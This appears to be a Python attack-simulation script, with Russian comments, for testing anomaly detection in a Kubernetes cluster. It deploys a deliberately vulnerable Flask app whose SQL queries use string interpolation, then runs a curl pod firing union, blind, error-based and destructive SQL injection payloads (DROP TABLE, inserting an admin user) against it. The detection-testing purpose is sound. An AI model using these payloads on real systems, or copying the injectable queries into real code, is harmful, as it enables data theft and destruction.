"""
s12_sql_injection.py — T1190 SQL Injection (Application-Layer Attack)
=====================================================================

Симулирует SQL-инъекцию через уязвимое веб-приложение в кластере:
1. Разворачивает простой Flask-приложение с намеренно уязвимым SQL-эндпоинтом
2. Отправляет серию SQL-injection payloads (union-based, boolean-based, time-based)
3. Попытки извлечь данные, перечислить таблицы, эскалировать привилегии

Ожидаемые сигналы:
  Logs:     feat_error_count (SQL ошибки в ответах)
            feat_unseen_templates (новые паттерны ошибок от SQLi)
            feat_error_ratio > 0.3
  Network:  feat_syn_count (множество HTTP-соединений)
            feat_lateral_flow_count (трафик к БД)
            feat_unique_external_dst (callback в union-based exfil)
  Metrics:  feat_cluster_cpu_spike_abs (тяжёлые запросы к БД)
            feat_container_restarts (если приложение падает)
  Audit:    feat_new_pod_count (деплой атак-пода)
            feat_exec_events_count (если exec в pod для сбора результатов)

MITRE ATT&CK: T1190 (Exploit Public-Facing Application)
                + T1059.004 (Command and Scripting Interpreter: SQL)
"""

import subprocess
import time

POD_NAME = "attack-sqli-scanner"
APP_NAME = "vuln-webapp"
APP_SERVICE = "vuln-webapp-svc"

# ── Уязвимое Flask-приложение (inline) ──────────────────────────────────────
# Намеренно уязвимый SQL-эндпоинт для симуляции
VULN_APP_MANIFEST = f"""
apiVersion: v1
kind: ConfigMap
metadata:
  name: vuln-webapp-code
data:
  app.py: |
    from flask import Flask, request, jsonify
    import sqlite3, os, traceback, time
    app = Flask(__name__)

    DB_PATH = "/tmp/app.db"

    def init_db():
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("CREATE TABLE IF NOT EXISTS users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, email TEXT, role TEXT)")
        c.execute("CREATE TABLE IF NOT EXISTS products (id INTEGER PRIMARY KEY, name TEXT, price REAL, description TEXT)")
        c.execute("CREATE TABLE IF NOT EXISTS admin_config (key TEXT, value TEXT)")
        # Sample data
        users = [
            (1, "admin", "admin123", "admin@company.com", "admin"),
            (2, "user1", "password1", "user1@company.com", "user"),
            (3, "user2", "secret42", "user2@company.com", "user"),
            (4, "api_service", "svc_token_abc", "api@internal", "service"),
        ]
        for u in users:
            try: c.execute("INSERT INTO users VALUES (?,?,?,?,?)", u)
            except Exception: pass  # noqa: E722 — ignore duplicate key on re-run
        products = [
            (1, "Widget A", 9.99, "Basic widget"),
            (2, "Widget Pro", 29.99, "Professional widget"),
        ]
        for p in products:
            try: c.execute("INSERT INTO products VALUES (?,?,?,?)", p)
            except Exception: pass  # noqa: E722 — ignore duplicate key on re-run
        configs = [("db_password", "postgres_super_secret"), ("api_key", "sk-live-abc123def456")]
        for c_item in configs:
            try: c.execute("INSERT INTO admin_config VALUES (?,?)", c_item)
            except Exception: pass  # noqa: E722 — ignore duplicate key on re-run
        conn.commit()
        conn.close()

    @app.route("/")
    def index():
        return jsonify({{"status": "ok", "endpoints": ["/api/users", "/api/search", "/api/product"]}})

    @app.route("/api/users")
    def get_user():
        user_id = request.args.get("id", "1")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        # VULNERABLE: direct string interpolation
        try:
            query = f"SELECT id, username, email, role FROM users WHERE id = {{user_id}}"
            app.logger.info(f"Executing query: {{query}}")
            c.execute(query)
            rows = c.fetchall()
            conn.close()
            return jsonify({{"users": [dict(zip(["id","username","email","role"], r)) for r in rows]}})
        except Exception as e:
            conn.close()
            app.logger.error(f"SQL Error: {{e}}")
            return jsonify({{"error": str(e), "query": query}}), 500

    @app.route("/api/search")
    def search():
        q = request.args.get("q", "")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        # VULNERABLE: LIKE injection
        try:
            query = f"SELECT * FROM products WHERE name LIKE '%{{q}}%' OR description LIKE '%{{q}}%'"
            c.execute(query)
            rows = c.fetchall()
            conn.close()
            return jsonify({{"results": rows}})
        except Exception as e:
            conn.close()
            app.logger.error(f"SQL Error: {{e}}")
            return jsonify({{"error": str(e)}}), 500

    @app.route("/api/product")
    def get_product():
        name = request.args.get("name", "Widget")
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        # VULNERABLE
        try:
            query = f"SELECT * FROM products WHERE name = '{{name}}'"
            c.execute(query)
            rows = c.fetchall()
            conn.close()
            return jsonify({{"products": rows}})
        except Exception as e:
            conn.close()
            return jsonify({{"error": str(e)}}), 500

    @app.route("/health")
    def health():
        return jsonify({{"status": "healthy"}})

    if __name__ == "__main__":
        init_db()
        app.run(host="0.0.0.0", port=8080)
---
apiVersion: apps/v1
kind: Deployment
metadata:
  name: {APP_NAME}
  labels:
    app: {APP_NAME}
    attack-scenario: s12-sql-injection
spec:
  replicas: 1
  selector:
    matchLabels:
      app: {APP_NAME}
  template:
    metadata:
      labels:
        app: {APP_NAME}
        attack-scenario: s12-sql-injection
    spec:
      containers:
      - name: webapp
        image: python:3.11-slim
        command: ["sh", "-c", "pip install flask && python /app/app.py"]
        ports:
        - containerPort: 8080
        volumeMounts:
        - name: code
          mountPath: /app
        resources:
          requests:
            cpu: "100m"
            memory: "128Mi"
          limits:
            cpu: "500m"
            memory: "256Mi"
      volumes:
      - name: code
        configMap:
          name: vuln-webapp-code
---
apiVersion: v1
kind: Service
metadata:
  name: {APP_SERVICE}
  labels:
    app: {APP_NAME}
spec:
  selector:
    app: {APP_NAME}
  ports:
  - port: 8080
    targetPort: 8080
  type: ClusterIP
"""

# ── SQL-injection payloads ──────────────────────────────────────────────────
# Organized by attack technique
SQLI_PAYLOADS = {
    "union_based": [
        "1 UNION SELECT 1,2,3,4",
        "1 UNION SELECT id,username,password,email FROM users",
        "1 UNION SELECT 1,sql,3,4 FROM sqlite_master WHERE type='table'",
        "1 UNION SELECT key,value,'x','y' FROM admin_config",
        "0 UNION ALL SELECT group_concat(username),group_concat(password),'c','d' FROM users",
    ],
    "boolean_based": [
        "1 AND 1=1",
        "1 AND 1=2",
        "1 AND (SELECT count(*) FROM users)>0",
        "1 AND (SELECT length(password) FROM users WHERE username='admin')>5",
        "1 AND (SELECT substr(password,1,1) FROM users WHERE username='admin')='a'",
        "1 AND (SELECT substr(password,2,1) FROM users WHERE username='admin')='d'",
        "1 AND (SELECT substr(password,3,1) FROM users WHERE username='admin')='m'",
    ],
    "time_based": [
        "1; SELECT CASE WHEN (1=1) THEN randomblob(100000000) ELSE 0 END",
        "1; SELECT CASE WHEN (SELECT count(*) FROM users)>0 THEN randomblob(50000000) ELSE 0 END",
    ],
    "error_based": [
        "1'",
        "1''",
        "1 OR 1=1--",
        "1' OR '1'='1",
        "1'; DROP TABLE users;--",
        "admin'--",
        "' OR 1=1 LIMIT 1--",
        "1 AND (SELECT 1 FROM(SELECT count(*),concat((SELECT password FROM users LIMIT 1),0x3a,floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)",
    ],
    "search_injection": [
        "' OR '1'='1",
        "'; DROP TABLE products;--",
        "%' UNION SELECT 1,username,password,email FROM users WHERE '%'='",
        "Widget%' AND 1=1 UNION SELECT null,null,null,null--",
    ],
    "product_injection": [
        "Widget' OR '1'='1",
        "Widget' UNION SELECT 1,'pwned',3,'data'--",
        "Widget'; INSERT INTO users VALUES(99,'hacker','hack','h@h.com','admin');--",
    ],
}

# ── Attack pod manifest ─────────────────────────────────────────────────────
ATTACK_POD_MANIFEST = f"""
apiVersion: v1
kind: Pod
metadata:
  name: {POD_NAME}
  labels:
    app: {POD_NAME}
    attack-scenario: s12-sql-injection
spec:
  restartPolicy: Never
  containers:
  - name: scanner
    image: curlimages/curl:latest
    command:
    - /bin/sh
    - -c
    - |
      echo "[sqli] SQL Injection attack started"
      TARGET="http://{APP_SERVICE}:8080"

      # Wait for webapp to be ready
      echo "[sqli] Waiting for target webapp..."
      for i in $(seq 1 30); do
        if curl -s "$TARGET/health" | grep -q "healthy"; then
          echo "[sqli] Target is ready."
          break
        fi
        sleep 2
      done

      echo "[sqli] Phase 1: Reconnaissance - enumerate endpoints..."
      curl -s "$TARGET/" | head -100
      curl -s "$TARGET/api/users?id=1" | head -100
      curl -s "$TARGET/api/search?q=Widget" | head -100
      curl -s "$TARGET/api/product?name=Widget" | head -100
      sleep 2

      echo "[sqli] Phase 2: Error-based injection probing..."
      for payload in "1'" "1''" "1 OR 1=1--" "1' OR '1'='1" "admin'--" "' OR 1=1 LIMIT 1--"; do
        echo "  Trying: $payload"
        curl -s -o /dev/null -w "%{{http_code}} " "$TARGET/api/users?id=$payload" 2>/dev/null
        sleep 0.5
      done
      echo ""
      sleep 2

      echo "[sqli] Phase 3: UNION-based data extraction..."
      for payload in \
        "1 UNION SELECT 1,2,3,4" \
        "1 UNION SELECT id,username,password,email FROM users" \
        "0 UNION ALL SELECT 1,sql,3,4 FROM sqlite_master WHERE type='table'" \
        "1 UNION SELECT key,value,'x','y' FROM admin_config" \
        "0 UNION ALL SELECT group_concat(username),group_concat(password),'c','d' FROM users"; do
        echo "  UNION: $payload"
        curl -s "$TARGET/api/users?id=$payload" | head -200
        sleep 1
      done
      sleep 2

      echo "[sqli] Phase 4: Boolean-based blind injection..."
      for payload in \
        "1 AND 1=1" "1 AND 1=2" \
        "1 AND (SELECT count(*) FROM users)>0" \
        "1 AND (SELECT length(password) FROM users WHERE username='admin')>5"; do
        echo "  Bool: $payload"
        curl -s -o /dev/null -w "%{{http_code}} " "$TARGET/api/users?id=$payload" 2>/dev/null
        sleep 0.3
      done
      echo ""
      sleep 2

      echo "[sqli] Phase 5: Search endpoint injection..."
      for payload in "' OR '1'='1" "'; DROP TABLE products;--" \
        "%25' UNION SELECT 1,username,password,email FROM users WHERE '%25'='"; do
        echo "  Search: $payload"
        curl -s "$TARGET/api/search?q=$payload" | head -200
        sleep 0.5
      done
      sleep 2

      echo "[sqli] Phase 6: Mass exploitation (rapid-fire)..."
      for i in $(seq 1 100); do
        curl -s -o /dev/null "$TARGET/api/users?id=1 UNION SELECT id,username,password,email FROM users" 2>/dev/null
        curl -s -o /dev/null "$TARGET/api/search?q=' OR '1'='1" 2>/dev/null
        curl -s -o /dev/null "$TARGET/api/users?id=1' OR '1'='1" 2>/dev/null
        sleep 0.1
      done

      echo "[sqli] Phase 7: Time-based blind injection (heavy queries)..."
      curl -s -o /dev/null -w "%{{http_code}} " \
        "$TARGET/api/users?id=1; SELECT CASE WHEN (1=1) THEN randomblob(100000000) ELSE 0 END" 2>/dev/null
      sleep 2
      curl -s -o /dev/null -w "%{{http_code}} " \
        "$TARGET/api/users?id=1; SELECT CASE WHEN (SELECT count(*) FROM users)>0 THEN randomblob(50000000) ELSE 0 END" 2>/dev/null
      echo ""

      echo "[sqli] SQL injection attack complete."
    resources:
      requests:
        cpu: "100m"
        memory: "64Mi"
"""

ATTACK_DURATION = 300  # ~5 minutes


def run(namespace: str = "default", dry_run: bool = False):
    print(f"[S12] Deploying vulnerable webapp + SQL injection scanner in '{namespace}'")
    print(f"      App: {APP_NAME}, Scanner: {POD_NAME}")
    print(f"      Duration: {ATTACK_DURATION}s")

    if dry_run:
        print("[DRY] Would deploy Flask app with SQLi-vulnerable endpoints")
        print(f"      Then scan with {len(sum(SQLI_PAYLOADS.values(), []))} injection payloads")
        return

    # Step 1: Deploy vulnerable webapp
    print("[S12] Deploying vulnerable webapp...")
    _apply(VULN_APP_MANIFEST, namespace)

    # Wait for webapp to be ready
    print("[S12] Waiting for webapp to start...")
    time.sleep(30)  # Flask + pip install needs time
    _wait_for_ready(APP_NAME, namespace, timeout=120)

    # Step 2: Deploy attack scanner
    print("[S12] Deploying SQL injection scanner...")
    _apply(ATTACK_POD_MANIFEST, namespace)

    print("[S12] Waiting for scanner pod to start...")
    _wait_for_phase(POD_NAME, namespace, "Running", timeout=60)

    print(f"[S12] Attack running. Duration: ~{ATTACK_DURATION}s")
    print(f"      Watch: kubectl logs -f {POD_NAME} -n {namespace}")

    _wait_for_phase(POD_NAME, namespace, "Succeeded", timeout=ATTACK_DURATION + 60)

    print("[S12] SQL injection attack complete. Cleaning up...")
    cleanup(namespace)


def cleanup(namespace: str = "default"):
    print("[S12] Cleaning up resources...")
    for resource in [
        f"pod/{POD_NAME}",
        f"deployment/{APP_NAME}",
        f"service/{APP_SERVICE}",
        "configmap/vuln-webapp-code",
    ]:
        subprocess.run(
            ["kubectl", "delete", resource, "-n", namespace,
             "--ignore-not-found", "--grace-period=0", "--force"],
            capture_output=True,
        )
    print("[S12] Cleanup done.")


def _apply(manifest: str, namespace: str):
    result = subprocess.run(
        ["kubectl", "apply", "-n", namespace, "-f", "-"],
        input=manifest.encode(), capture_output=True,
    )
    if result.returncode != 0:
        raise RuntimeError(f"kubectl apply failed: {result.stderr.decode()}")
    for line in result.stdout.decode().strip().split("\n"):
        print(f"     {line}")


def _wait_for_phase(name: str, namespace: str, phase: str, timeout: int = 90):
    deadline = time.time() + timeout
    while time.time() < deadline:
        result = subprocess.run(
            ["kubectl", "get", "pod", name, "-n", namespace,
             "-o", "jsonpath={.status.phase}"],
            capture_output=True, text=True,
        )
        current = result.stdout.strip()
        if current == phase:
            print(f"     Phase: {phase}")
            return
        if current == "Failed":
            print("     Pod failed")
            return
        time.sleep(8)
    print(f"     Timeout waiting for {phase}")


def _wait_for_ready(deployment: str, namespace: str, timeout: int = 120):
    deadline = time.time() + timeout
    while time.time() < deadline:
        result = subprocess.run(
            ["kubectl", "get", "deployment", deployment, "-n", namespace,
             "-o", "jsonpath={.status.readyReplicas}"],
            capture_output=True, text=True,
        )
        ready = result.stdout.strip()
        if ready and int(ready) > 0:
            print(f"     Webapp ready (replicas={ready})")
            return
        time.sleep(5)
    print("     Timeout waiting for webapp ready")
